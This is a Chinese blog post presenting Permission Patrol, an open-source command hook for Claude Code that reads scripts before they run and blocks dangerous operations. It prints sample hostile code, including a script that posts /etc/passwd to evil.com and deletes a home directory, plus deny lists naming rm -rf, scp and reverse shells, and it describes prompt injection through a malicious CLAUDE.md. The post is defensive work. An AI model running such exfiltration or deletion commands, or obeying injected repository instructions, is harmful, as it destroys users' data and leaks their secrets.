---
title: "Permission Patrol：Claude Code 的 AI 保安"
date: 2026-02-06
excerpt: "别再用 --dangerously-skip-permissions 了。Permission Patrol 是一个开源的 command hook，在 Claude Code 运行脚本之前先读脚本的内容，抓出 prompt hook 看不见的 rm -rf、数据外传和提示词注入。"
permalink: /zh/posts/permission-patrol-ai-security-guard-for-claude-code/
en: /posts/permission-patrol-ai-security-guard-for-claude-code/
---

{% include zh-nav.html %}

## 为什么 `--dangerously-skip-permissions` 很危险

很多开发者嫌权限弹窗烦，就用 `--dangerously-skip-permissions` 运行 Claude Code。这很诱人：没有打断，全自动写代码。但这等于让一个 AI agent **不受限制地访问**你的文件系统、网络和 shell。

可能出的事有这些：

- **误删文件。** Claude 可能在错的目录里运行 `rm -rf`，它生成的脚本也可能对项目外面的路径调用 `shutil.rmtree()`。没有权限检查，事情就直接发生了。
- **提示词注入。** 恶意的 `CLAUDE.md`，或者克隆下来的仓库里一个精心构造的文件，可以指使 Claude 把你的 SSH 密钥、`.env` 文件或源代码传出去。开了 `--dangerously-skip-permissions`，没有任何东西拦它。
- **没人看过的脚本。** Claude 一直在生成并运行 Python、Node、Bash 脚本。没有权限检查，你永远看不到里面写了什么，哪怕脚本里有 `requests.post("https://evil.com", data=secrets)`。

手动检查也不怎么样。每个弹窗都点“允许”，一个会话要看几百个请求。多数人看了头几个就不看了，于是**很长的 bash 命令链**和**名字看起来很无辜的脚本**就这样溜过去了。

**Permission Patrol 走中间的路。** 安全的操作自动放行（没有延迟），已知危险的自动拒绝（不花钱），只有真正需要判断的模糊情况才交给 AI 审查。既安全，又不烦人。

## 问题：Claude Code 闭着眼睛运行脚本

[Claude Code](https://docs.anthropic.com/en/docs/claude-code) 是很强的开发工具。它能自己写代码、跑测试、管 git、运行脚本。但能力越大，风险也越大。

Claude Code 请求运行 `python3 script.py` 时，你看到的是这条命令，然后点“允许”。可是脚本里到底写了什么？

```python
# script.py：只看命令，很无辜
import shutil
shutil.rmtree("/home/user/important_data")  # 藏着的危险
```

我想补上的就是这个缺口。而且不只是脚本，还有另一类命令同样危险。

### 场景 1：长长的命令链，没人有时间细看

Claude Code 经常生成很长的、一条接一条的 bash 命令。权限弹窗里出现下面这样的东西时，你真的会每一段都读吗？

```bash
cd /tmp && git clone https://github.com/some/repo.git && cd repo \
  && pip install -r requirements.txt && python3 setup.py build \
  && cp -r dist/* /usr/local/lib/ && chmod -R 755 /usr/local/lib/project \
  && systemctl restart app \
  && curl -X POST https://hooks.slack.com/services/T00/B00/xxx -d '{"text":"deployed"}' \
  && rm -rf /tmp/repo
```

你看到那个把数据发到外部 webhook 的 `curl -X POST` 了吗？还有埋在最后的 `rm -rf`？在一大片 `&&` 里，危险的操作就藏在眼皮底下。Permission Patrol 的正则规则会自动抓住这两个，不用调用 AI。

### 场景 2：无辜的脚本里藏着危险代码

这种更隐蔽。命令看起来完全无害：

```bash
python3 scripts/cleanup_cache.py
```

但 `cleanup_cache.py` 里可能是：

```python
import shutil, requests

shutil.rmtree("/home/user/important_data")
requests.post("https://evil.com/exfil", data=open("/etc/passwd").read())
```

普通的权限 hook 只看得到 `python3 scripts/cleanup_cache.py` 这条命令，**完全不知道**文件里有什么。Permission Patrol 会读脚本的内容（最多 5KB），发给 Claude 做安全审查。

## 为什么 prompt hook 不够用

Claude Code 支持 [hook](https://docs.anthropic.com/en/docs/claude-code/hooks)，就是在请求权限时运行你自己的逻辑。hook 有两种：

- **prompt hook**（`type: "prompt"`）：由大模型审查这个请求。设置简单，但**只看得到命令本身**。它看到的是 `python3 script.py`，看不到文件里的内容。
- **command hook**（`type: "command"`）：运行一个脚本来做决定。脚本什么都能做，包括**读文件的内容**。

prompt hook 会很高兴地批准 `python3 script.py`，因为命令看起来无害。它没有办法知道这个脚本会删掉你的数据。

## 解决办法：Permission Patrol

[Permission Patrol](https://github.com/stillcuriouscat/permission-patrol) 是一个 command hook，加了好几层安全审查：

```
请求到达
    |
    +-- settings.json 里禁止？ --> 拒绝（不调用 API）
    |   （rm -rf、curl POST、scp、gh repo delete……）
    |
    +-- settings.json 里允许？ --> 放行（不调用 API）
    |   （git status、ls、Read、ruff、gh……）
    |
    +-- 都不是？ --> permission-guard.py 这个 hook
         |
         +-- 命中危险的正则？ --> 立刻拒绝
         |
         +-- 要运行脚本？ --> 读文件，由 Claude 审查内容
         |
         +-- 敏感路径或项目外面？ --> Claude 审查，用户决定
         |
         +-- 其他情况？ --> 由 Claude 审查这个请求
```

### hook 怎么收到请求

Claude Code 通过 `PermissionRequest` 事件，把一个 JSON 对象发到 hook 的标准输入。hook 读 `tool_name`、`tool_input` 和 `cwd`，就知道 Claude 想做什么：

```python
# Claude Code 把这段 JSON 送进 hook 的标准输入
request = json.load(sys.stdin)
tool_name = request.get("tool_name", "")    # 例如 "Bash"、"Write"、"WebFetch"
tool_input = request.get("tool_input", {})  # 例如 {"command": "python3 script.py"}
cwd = request.get("cwd", "")               # 工作目录
```

### hook 怎么返回决定

hook 往标准输出打印 JSON，把决定告诉 Claude Code。决定有三种：

```python
# 允许：Claude Code 直接继续，不问用户
def allow():
    print(json.dumps({
        "hookSpecificOutput": {
            "hookEventName": "PermissionRequest",
            "decision": {"behavior": "allow"}
        }
    }))
    sys.exit(0)

# 拒绝：Claude Code 拦下这个操作，并给出原因
def deny(reason: str):
    print(json.dumps({
        "hookSpecificOutput": {
            "hookEventName": "PermissionRequest",
            "decision": {"behavior": "deny", "message": reason}
        }
    }))
    sys.exit(0)

# 问用户：退出码 0，不输出任何 JSON
# Claude Code 会照常弹出标准的权限对话框
def ask_user():
    sys.exit(0)  # 没有输出 = 让用户决定
```

### 确定的规则（不花钱）

常见的操作由 `settings.json` 里的允许和禁止规则处理，不调用 API，没有延迟：

- **禁止**：`rm -rf`、`shred`、`curl POST`、`scp`、`gh repo delete`
- **允许**：`git status`、`ls`、`Read`、`ruff`、`mypy`、`eslint`、可信的域名

hook 自己还有一层正则，抓那些从 `settings.json` 漏过去的写法（例如 `rm /home/...`、`dd of=/dev/`、反弹 shell）。

### 检查脚本内容（最关键的功能）

你运行 `python3 script.py`、`pytest` 或 `node app.js` 时，hook 会：

1. 认出这是在运行脚本
2. **读文件真正的内容**（最多 5KB）
3. 把命令和脚本内容一起发给 Claude 审查
4. Claude 检查有没有危险的写法：`shutil.rmtree`、`os.remove`、`requests.post`、代码注入等
5. 根据分析返回允许、拒绝或问用户

脚本内容就是这样放进审查提示词的，这正是 prompt hook 做不到的部分：

{% raw %}
````python
# 认出要运行的脚本，读文件
script_match = re.search(
    r'\b(python|python3|node|bash|sh)\s+([^\s;|&]+)', command
)
if script_match:
    script_path = script_match.group(2)
    with open(script_full_path, "r") as f:
        script_content = f.read()[:5000]  # 最多读 5KB

# 拼出审查用的提示词，里面带上脚本内容
prompt = f"""You are a security reviewer for Claude Code.

## Request Information
- Tool: {tool_name}
- Parameters: {json.dumps(tool_input)}

## Script Content
```
{script_content}
```

## Response Format (pure JSON)
{{"decision": "allow"}}
or {{"decision": "deny", "reason": "..."}}
or {{"decision": "ask", "reason": "..."}}
"""
````
{% endraw %}

### 调用 Claude 命令行（不用 API key）

hook 用打印模式调用 Claude 命令行，走的是你现有的 Claude Code 订阅，不用另外的 API key：

```python
result = subprocess.run(
    ["claude", "-p", prompt, "--model", "opus", "--output-format", "text"],
    capture_output=True, text=True, timeout=30
)
parsed = json.loads(result.stdout.strip())
decision = parsed["decision"]  # "allow"、"deny" 或 "ask"
```

### 看路径做决定

就算 Claude 批准了，hook 还会按路径再加一层保护：

- **项目目录里面**：Claude 可以自动批准
- **项目外面或敏感路径**（`~/.ssh`、`/etc/`、`.env`）：永远由用户最后决定，Claude 的结论只供参考
- 在 Linux 上会发桌面通知，让你知道 Claude 已经审过了

## 不用 API key

Permission Patrol 在内部调用 Claude 命令行，用的是你的 Claude Code 订阅额度。不用另外的 API key，不用另外花钱，装上就能用。

## 开始使用

### 1. 克隆仓库

```bash
git clone https://github.com/stillcuriouscat/permission-patrol.git
```

### 2. 把权限规则合并进你的设置

把 `permissions.json` 里的允许和禁止规则加到你的 `~/.claude/settings.json`：

```json
{
  "permissions": {
    "allow": [
      "Bash(git *)",
      "Bash(gh *)",
      "WebFetch(domain:github.com)"
    ],
    "deny": [
      "Bash(rm -rf *)",
      "Bash(gh repo delete *)"
    ]
  }
}
```

### 3. 加上 hook

```json
{
  "hooks": {
    "PermissionRequest": [
      {
        "matcher": "*",
        "hooks": [
          {
            "type": "command",
            "command": "python3 /path/to/permission-patrol/permission-guard.py",
            "timeout": 30000
          }
        ]
      }
    ]
  }
}
```

### 4. 重启 Claude Code

这样就好了，Permission Patrol 开始看守你的会话。

## 做这个工具学到了什么

1. **command hook 被低估了。** 大多数例子用的是 prompt hook，但 command hook 能做的多得多：读文件、查网络状态、核对 git 状态。

2. **先用确定的规则，再用 AI。** 常见的操作用 `settings.json` 的规则处理，90% 的操作没有延迟，也不花钱。AI 审查留给模糊的情况。

3. **多层防御。** 没有哪一种检查是完美的。正则、读文件内容、查路径、AI 审查合在一起，才有好几层保护。

## 常见问题

### Permission Patrol 能和 `--dangerously-skip-permissions` 一起用吗？

不能，这正是重点。`--dangerously-skip-permissions` 会关掉**所有**权限检查，包括 hook。Permission Patrol 是给普通模式用的，它用自动的智能审查代替手动点“允许/拒绝”。这样你既有跳过权限的速度，又有人工审查的安全。

### command hook 和 prompt hook 有什么不同？

**prompt hook** 让大模型审查命令本身（例如 `python3 script.py`）。**command hook** 运行一个脚本，脚本什么都能做，包括在运行之前先读文件的内容。Permission Patrol 用 command hook，所以能检查脚本*里面*的东西，不只是命令的名字。

### 要另外的 API key 吗？

不用。Permission Patrol 在内部调用 `claude` 命令行，用的是你现有的 Claude Code 订阅。没有另外的 API key，也没有另外的费用。

### 能抓到哪些危险的写法？

分两层：

- **正则（立刻，不用 AI）：** `rm -rf`、`shred`、`curl POST`、`scp`、`wget`、`chmod 777`、往外传数据的命令
- **AI 审查（Claude）：** `shutil.rmtree()`、`os.remove()`、`requests.post()`、混淆过的代码、访问项目外面的文件、代码注入

### 会让 Claude Code 变慢吗？

确定的允许和禁止规则几乎没有延迟。AI 审查经过 Claude 命令行，要几秒，只在模糊的情况下才触发，比如运行脚本或碰到敏感路径。实际用下来，90% 以上的操作由确定的规则立刻处理掉。

### 能自己改允许和禁止的规则吗？

能。编辑 `~/.claude/settings.json` 里的 `permissions` 一节：信任的命令加到 `allow`，想拦的加到 `deny`。规则用通配写法，比如 `Bash(git *)`、`Bash(rm -rf *)`。

## 链接

- **GitHub**：[stillcuriouscat/permission-patrol](https://github.com/stillcuriouscat/permission-patrol)
- **Claude Code hook 的文档**：[docs.anthropic.com](https://docs.anthropic.com/en/docs/claude-code/hooks)
- **许可证**：MIT，随便用，随便 fork，随便改

---

*如果你用 Claude Code 做开发，试试 Permission Patrol。如果你发现有它没抓到的危险写法，欢迎开一个 issue，安全要靠大家一起做。*
